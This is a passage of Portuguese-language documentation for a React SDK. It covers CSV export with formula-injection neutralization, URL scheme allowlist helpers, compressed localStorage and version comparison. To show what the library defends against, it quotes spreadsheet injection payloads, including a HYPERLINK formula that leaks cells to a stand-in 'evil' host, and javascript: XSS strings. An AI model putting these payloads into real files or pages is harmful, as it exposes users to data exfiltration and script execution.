| `toCsv(rows, columns, options?)` | Devolve o arquivo inteiro como `string`. |
| `downloadCsv(rows, columns, fileName?, options?)` | Monta o blob `text/csv;charset=utf-8` e passa pro `shareOrDownloadBlob`. |
| `CsvColumn<T>` | `{ key, header, csv? }` |
| `CsvOptions` | `{ delimiter?: "," \| ";", bom?: boolean, neutralizeFormulas?: boolean }` — defaults `","`, `true` e `true`. |

!!! danger "A coluna do `DataTable` **não** serve direto quando tem `render`"
    `DataTableColumn.render` devolve `ReactNode`. Exportar isso escreve `[object Object]` justamente na coluna que tem badge, link ou data formatada — a mais importante da tabela. Uma coluna **sem** `render` é estruturalmente compatível e pode ser reaproveitada; com `render`, dê o acessor `csv`.

!!! check "Escaping RFC 4180, e o BOM que o Excel pt-BR exige"
    Campo com o delimitador, com aspas ou com quebra de linha vira campo citado — e, com `neutralizeFormulas` ligado, também o texto que tem `,`, `;` ou TAB, seja qual for o delimitador (ver abaixo) —, e cada aspas interna é duplicada. O arquivo termina as linhas com `\r\n`. O BOM vem por padrão porque sem ele o Excel em pt-BR lê UTF-8 como Latin-1 e todo acento vira mojibake.

!!! check "Fórmula vira texto por padrão (CSV injection)"
    Campo de texto que começa com `=`, `+`, `-`, `@`, TAB ou CR é tratado como início de **fórmula** pela lista da OWASP — Excel e Google Sheets leem assim; o LibreOffice 26.2 avaliou só o `=` (tabela abaixo). Abrir o arquivo avalia a fórmula. Um nome de usuário `=HYPERLINK("https://evil/?d="&A1,"ver")` vira um link que vaza as outras células. Por isso `toCsv` e `downloadCsv` prefixam `'` nesses campos, como recomenda a OWASP: o LibreOffice 26.2 importou `=1+2` como a fórmula `of:=1+2` (valor `3`) antes, e como o texto `'=1+2` depois.

    Número não é tocado: célula `number`, ou texto que é só número (`"-5"`, `"-1.234,56"`, `"+42"`), não pode ser fórmula — e prefixar transformaria todo valor negativo do relatório em texto. O `"-"` sozinho também fica como está: é o placeholder de "sem valor" e não tem operando para virar fórmula. O custo é o `'` visível no texto neutralizado. Se o arquivo vai pro importador de outro sistema, e não pra planilha de uma pessoa, desligue com `{ neutralizeFormulas: false }` e os bytes saem como vieram.

Como cada entrada é lida, medido convertendo o CSV com o LibreOffice 26.2 headless (`soffice --headless --infilter="CSV:59,34,76,1" --convert-to fods`) e lendo o `table:formula` de cada célula:

| Entrada | Sem prefixo (`neutralizeFormulas: false`) | Com prefixo (padrão) |
| --- | --- | --- |
| `=1+2` | fórmula, valor `3` | texto `'=1+2` |
| `=HYPERLINK("http://…/?d="&A1,"x")` | fórmula | texto |
| `+55 (11) 99999-9999` | texto | texto `'+55 (11) 99999-9999` |
| `@maria` | texto | texto `'@maria` |
| `-` | texto | texto `-` (isento) |
| TAB + `=1+1` | texto | texto `'` + TAB + `=1+1` (medido antes do #481; hoje o campo também sai entre aspas, ver abaixo) |
| espaço + `=1+1` | texto | texto (não é gatilho) |
| `\n=1+1` (campo entre aspas) | texto | texto (não é gatilho) |

O LibreOffice só avaliou o `=`. `+`, `@` e TAB seguem no gatilho porque Excel e Google Sheets os leem como início de fórmula — essa é a lista da OWASP, e ela não foi medida aqui no Excel.

!!! tip "Delimitador `;` é o certo em locale pt-BR"
    Onde o separador decimal é a vírgula, o Excel abre um CSV separado por vírgula **em uma coluna só**. `{ delimiter: ";" }` resolve — e o escaping acompanha, citando o campo que contém `;`.

!!! check "Texto com o separador do outro locale sai entre aspas"
    O mesmo arquivo costuma ser aberto por planilhas com separadores diferentes: num CSV com `,`, um Excel pt-BR pode partir a linha em `;`. Por isso o texto que tem `,`, `;` ou TAB **sempre** sai entre aspas, seja qual for o delimitador. Campo entre aspas não é dividido pela planilha, então o trecho depois do separador nunca começa uma célula — e o texto do usuário sai intacto, sem `'` no meio. Com o delimitador padrão:

    | Entrada | Antes (até a 0.77) | Agora |
    | --- | --- | --- |
    | `x;=HYPERLINK(CHAR(104)&A1)` | `x;=HYPERLINK(CHAR(104)&A1)` | `"x;=HYPERLINK(CHAR(104)&A1)"` |
    | `a,=1+2` (com `delimiter: ";"`) | `a,=1+2` | `"a,=1+2"` |
    | `x` + TAB + `=1+2` | `x` + TAB + `=1+2` | `"x` + TAB + `=1+2"` |
    | TAB + `=1+1` | `'` + TAB + `=1+1` | `"'` + TAB + `=1+1"` (um prefixo só, no início) |
    | `-1.234,56` (com `delimiter: ";"`) | `-1.234,56` | `-1.234,56` (número puro: sem aspas) |

    O `'` continua só no início do campo, como antes. Saída medida com `toCsv` nas duas versões; nenhuma planilha estava disponível no ambiente, então **como** o Excel e o LibreOffice leem esses arquivos não foi medido. `{ neutralizeFormulas: false }` desliga isso também e mantém a citação só pelo delimitador.

!!! info "`0` e `false` são exportados; `null` e `undefined` viram campo vazio"
    Vazio é ausência, não falsidade. Tratar `0` como vazio é como um relatório passa a sub-reportar toda linha que legitimamente vale zero. `Date` sai em ISO, que qualquer sistema reimporta sem adivinhar formato.

!!! note "Lista vazia gera o cabeçalho, não um arquivo vazio"
    Quem abre precisa ver quais colunas pediu. Arquivo de zero byte parece erro de exportação.

---

## URL que veio de outra pessoa — `safeLinkUrl`, `safeImageUrl`, `safeAttachmentUrl`

Todo `href` montado com dado de usuário é um lugar onde `javascript:alert(1)` vira script no clique. O React 19 troca um `href` `javascript:` por um stub que lança erro, mas o SDK aceita React 18 — e o 18 só avisa no console. Medido com `react-dom` 18.3.1: o `href` sai literal, e clicar roda o script no Chromium 153 e no Firefox 155, **mesmo com `download`** no `<a>`.

Os três helpers são a mesma allowlist de esquema que o `Markdown` e o `Chat` usam por dentro. Devolvem a URL, ou `null` quando ela não pode virar `href`/`src`:

```tsx
import { safeAttachmentUrl, safeImageUrl, safeLinkUrl } from "tempest-react-sdk";

export function Anexo({ url, nome }: { url: string; nome: string }) {
  const href = safeAttachmentUrl(url);
  return href ? (
    <a href={href} download={nome}>
      {nome}
    </a>
  ) : (
    <span>{nome}</span>
  );
}

safeLinkUrl("https://x.dev"); // "https://x.dev"
safeLinkUrl("JaVaScRiPt:alert(1)"); // null
safeImageUrl("data:image/svg+xml;base64,PHN2Zz4="); // null
```

| Helper | Aceita | Use em |
| --- | --- | --- |
| `safeLinkUrl` | `http`, `https`, `mailto`, `tel`, `sms`, relativa | link que a pessoa clica |
| `safeImageUrl` | o mesmo + `data:image/` raster (png/jpeg/gif/webp/avif/bmp) | `src` de imagem |
| `safeAttachmentUrl` | `http`, `https`, `blob`, relativa + `data:image/` raster | arquivo pra baixar — `blob:` é o upload ainda em voo |

!!! check "Allowlist, não blocklist"
    Antes de comparar, os três tiram espaço e caractere de controle, então `java\tscript:` e `\u0001javascript:` caem como `javascript:`. Uma blocklist teria que enumerar cada grafia; a allowlist recusa o que não conhece.

!!! info "`safeAttachmentUrl` devolve a URL como veio"
    O esquema é julgado na forma normalizada, mas o retorno é o original: normalizar apaga espaço, e `/arquivos/relatório final.pdf` é um caminho real. A normalização só **remove** caracteres — mais do que o parser de URL do navegador remove —, então não há esquema que ele veja e o helper não.

## Storage comprimido — `compressedStorage`

`localStorage` dá cerca de **5 MB por origem** e cobra **dois bytes por caractere**. Um app offline-first que guarda estado de verdade — um save de jogo, um rascunho longo, um cache de catálogo — bate nesse teto antes do que parece, e o sintoma é um `QuotaExceededError` no meio de uma escrita, não um aviso.

`compressedStorage` é o mesmo wrapper tipado do `storage`, só que gzipando o que escreve:

```ts
import { compressedStorage } from "tempest-react-sdk";

compressedStorage.set("save", { level: 12, inventory: items });

const save = compressedStorage.get("save", null);
```

- `get<T>(key, fallback)` — descomprime e faz parse. Chave ausente, ilegível ou corrompida devolve `fallback`; nunca lança.
- `set<T>(key, value)` — comprime e grava.
- `remove(key)` — apaga a chave.

!!! tip "Mesma implementação dos dois, via `createJsonStorage`"
    `storage` e `compressedStorage` são a **mesma** função por baixo —
    `createJsonStorage(codec)` — então a superfície dos dois não pode divergir. Até
    a v0.44.0 o comprimido era uma cópia escrita à mão das mesmas guardas, e **não
    tinha `remove`**, enquanto a docstring dele prometia que os dois eram
    intercambiáveis no call site. Quem seguiu a promessa quebrou no primeiro
    `remove`.

    Codec próprio é o mesmo caminho:

    ```ts
    import { createJsonStorage } from "tempest-react-sdk";

    // Um store que cifra antes de gravar.
    const secrets = createJsonStorage({
      serialize: (value) => encrypt(JSON.stringify(value)),
      deserialize: (raw) => JSON.parse(decrypt(raw)),
    });
    ```

    Se o codec **lançar**, o valor é gravado como JSON puro em vez de descartado:
    registro maior ainda carrega, registro ausente não. Só um valor que nem JSON
    representa (referência circular) perde a escrita.

!!! check "Leitura limitada a 64 MiB descomprimidos"
    O deflate chega a ~1000:1 em dado repetitivo (medido com fflate: 20 MB de `"A"` viram 19 551 bytes), então os ~5 MB de `localStorage` de uma origem poderiam pedir gigabytes na leitura. O `decompressFromString` lê o tamanho declarado no trailer do gzip e recusa acima de 64 MiB **antes** de alocar — o fflate nunca passa do tamanho declarado, então o limite vale mesmo quando o trailer mente. Valor corrompido falha rápido em vez de travar a aba; o `compressedStorage` devolve o fallback, como em qualquer leitura que falha.

### O formato é autodescritivo

Cada valor gravado leva o prefixo `~tgz1:`. Isso resolve o problema chato de ligar compressão numa chave que já existe: uma leitura sem o marcador cai no `JSON.parse` normal, então **os dados que já estavam lá continuam legíveis**. Nada de migração, nada de save órfão.

O mesmo caminho cobre a escrita degradada: se a compressão falhar, o valor é gravado como JSON puro em vez de descartado — um registro maior ainda carrega, um ausente não.

!!! note "Por que base64, e não empacotar em UTF-16"
    Base64 gasta um terço a mais de caracteres que os bytes comprimidos, e o `localStorage` ainda cobra dois bytes por caractere em cima disso. Empacotar os bytes direto em code units UTF-16 seria mais denso, mas surrogates soltos não sobrevivem a toda implementação de storage nem a um round-trip de JSON — e um save que decodifica em lixo é muito pior que um save maior. Mesmo com essa folga, um JSON típico fica bem abaixo de um terço do tamanho original.

### Com `useLocalStorage`

Para estado React, passe o codec em vez de usar a API imperativa — você ganha a sincronia entre abas e o guard de SSR do hook de graça:

```ts
import { compressedStorageCodec, useLocalStorage } from "tempest-react-sdk";

const [save, setSave] = useLocalStorage("save", EMPTY_SAVE, compressedStorageCodec);
```

`compressToString` / `decompressFromString` também são exportados soltos, para quando o destino não é `localStorage` (um `POST` de backup, um `IndexedDB`).

!!! warning "Não é para tudo"
    Comprimir custa CPU nas duas pontas. Para uma preferência de tema ou um flag booleano, use o `storage` normal — o ganho é zero e o custo não. `compressedStorage` vale a partir de payloads na casa das dezenas de KB.

## String crua — `getRaw` e `setRaw`

`get`/`set` passam pelo codec **nas duas pontas**: `storage.set("tema", "dark")` grava `"dark"` — com as aspas. Isso é certo enquanto a chave é sua, e é um problema silencioso no dia em que ela não é:

```ts
import { storage } from "tempest-react-sdk";

localStorage.setItem("tema", "dark"); // o que o app já tinha, ou outra lib

storage.get("tema", "system"); // "system" — o JSON.parse falhou e caiu no fallback
storage.getRaw("tema"); // "dark"

storage.setRaw("tema", "dark"); // grava dark, sem aspas — o leitor antigo continua lendo
```

- `getRaw(key)` — devolve a string exatamente como está, ou `null` (chave ausente, storage indisponível).
- `setRaw(key, value)` — grava a string exatamente como veio.

Mesma política best-effort do par JSON: SSR-safe, nunca lança, silencia erro de quota e de modo privativo.

!!! danger "Adotar o `storage` numa chave que já existe é migração, não troca de import"
    Sem o par cru, trocar `localStorage.getItem` por `storage.get` faz duas coisas ao mesmo tempo: a leitura do valor antigo cai no `catch` e devolve o fallback, e a primeira escrita substitui o valor por uma versão entre aspas que o código antigo não reconhece mais. **Nada falha visivelmente.** Numa PWA instalada isso é preferência do usuário resetada; quando a chave guarda refresh token, é logout.

    Use `getRaw`/`setRaw` na chave que já existe, ou migre-a de propósito — lendo com `getRaw` e regravando com `set`.

!!! tip "Interop com quem não fala JSON"
    A chave `tempest-theme` do `ThemeProvider` é o exemplo dentro do próprio SDK: ela guarda `dark` puro, porque é lida também pelo script inline de `themeInitScript()`, antes de qualquer JavaScript do app rodar. Desde a v0.65.0 o `ThemeProvider` usa `storage.getRaw`/`setRaw`, então há um caminho só de acesso ao `localStorage` no SDK — e a chave continua legível por quem a lê à mão.

!!! note "Também vale para store com codec"
    `getRaw` num `compressedStorage` devolve a string comprimida com o marcador `~tgz1:`, sem descomprimir: cru quer dizer *sem codec*, não *sem compressão especificamente*.

---

## Versões — `compareVersions`

Compara duas versões `x.y.z` e devolve `-1` (mais velha), `0` (igual) ou `1`
(mais nova). É o teste que decide quando mostrar a
[`ForceUpdatePage`](./components/status-pages.md#forceupdatepage-e-compareversions):

```ts
import { compareVersions } from "tempest-react-sdk";

compareVersions("1.10.0", "1.9.9"); // 1 — compara número, não texto
compareVersions("1.2", "1.2.0"); // 0 — segmento que falta vale 0
compareVersions("2.0.0-beta.1", "2.0.0"); // 0 — sufixo -…/+… é ignorado, como no SDK nativo
```

---

## Recap

- Importe qualquer helper direto de `tempest-react-sdk` — todos são exports nomeados, puros e tree-shakable.
- **Planilhas**: `writeXlsx(headers, rows)` gera um `.xlsx` UTF-8 de uma aba como `Uint8Array` (sem drama de BOM do CSV).
- **ZIP**: `createZip(entries, { onProgress })` monta planilha + fotos em fatias de ~8 ms, sem travar a tela, e guarda sem recomprimir o que já é comprimido.
- **CSV**: `toCsv(rows, columns)` escreve o arquivo com escaping RFC 4180 e BOM, e neutraliza fórmula por padrão; `downloadCsv(...)` entrega direto ao usuário.
- **URL de usuário**: `safeLinkUrl`, `safeImageUrl` e `safeAttachmentUrl` devolvem a URL ou `null` — allowlist de esquema antes de qualquer `href`/`src`.
- **Datas e percentuais**: `formatDate("2026-11-16")` mostra o dia 16 em qualquer fuso e `formatTime` dá `HH:mm` de um instante ou de uma coluna `time`; `formatDateForInput` dá o `yyyy-MM-dd` que o `<input type="date">` exige e `formatDateTimeForInput` dá o `yyyy-MM-ddTHH:mm` do `<input type="datetime-local">` (os dois pelas partes locais, sem o desvio de UTC); `percentOf` devolve `0` em vez de `NaN` quando a base é zero; `formatPercent(v, { mode: "truncate" })` corta sem erro de ponto flutuante; `relativeDayLabel` dá "Hoje"/"Ontem"/data pelo dia do calendário local.
- **Storage comprimido**: `compressedStorage.get/set` gzipa o que grava; formato autodescritivo (`~tgz1:`) lê valores antigos sem migração. Com React, `useLocalStorage(key, def, compressedStorageCodec)`.
- **Arrays/Objetos**: `groupBy`, `uniqueBy`, `chunk`, `range`, `pick`, `omit`, `deepMerge`, `isEmpty` — sempre imutáveis; `deepMerge` substitui arrays em vez de fundir.
- **Guards**: `isDefined`, `isString`, `isNumber`, `isPlainObject`, `assertNever` — narrowing seguro + exaustividade em `switch`.
- **Funções**: `debounce`/`throttle` (com `.cancel()`), `once`, `memoizeOne` para controlar execução.
- **Promises/IDs/Strings/Números**: `sleep`, `withTimeout`, `randomId`, `capitalize`/`camelCase`/`kebabCase`/`pluralize`, `formatBytes`/`formatCompactNumber`.

## Veja também

- [Hooks utilitários](./hooks.md) — `useDebounce` é a versão React de `debounce`.
- [Utilitários & headless](./components/utility.md) — componentes que embrulham parte desses helpers (`Money`, `RelativeTime`).
